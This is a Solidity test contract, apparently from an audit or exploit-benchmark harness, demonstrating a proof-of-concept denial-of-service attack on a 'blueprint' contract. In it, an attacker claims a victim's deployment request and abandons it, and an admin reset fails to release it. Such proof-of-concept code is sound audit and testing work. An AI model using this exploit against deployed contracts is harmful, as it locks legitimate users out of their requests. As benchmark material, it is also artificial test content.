// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L10_r2 is ExhibitHarness {
    address constant VICTIM = address(0xCAFE);
    address constant ATTACKER = address(0xBEEF);
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function _createRequest(address user, bytes32 pid) private returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);
        _attacker(ATTACKER);

        bytes32 pid1 = bytes32(uint256(0x1111));
        bytes32 pid2 = bytes32(uint256(0x2222));
        bytes32 req1 = _createRequest(VICTIM, pid1);
        bytes32 req2 = _createRequest(VICTIM, pid2);

        // Legitimate worker can claim a fresh request before the attack.
        vm.startPrank(WORKER);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legit worker could not claim before attack");

        // Attacker claims the victim's second request and abandons it.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Admin mitigation attempt: reset agent creation status for the victim.
        blueprint.resetAgentCreationStatus(VICTIM, 1);

        // The reset does NOT free the request from the malicious worker.
        (, address dw) = blueprint.requestDeploymentStatus(req2);
        assertEq(dw, ATTACKER, "reset freed worker binding");

        // A fresh legitimate worker still cannot claim the request.
        vm.startPrank(WORKER);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        vm.stopPrank();
        assertFalse(okAfter, "legit worker could claim after reset");

        _impact("dos_blocked", 1);
    }
}

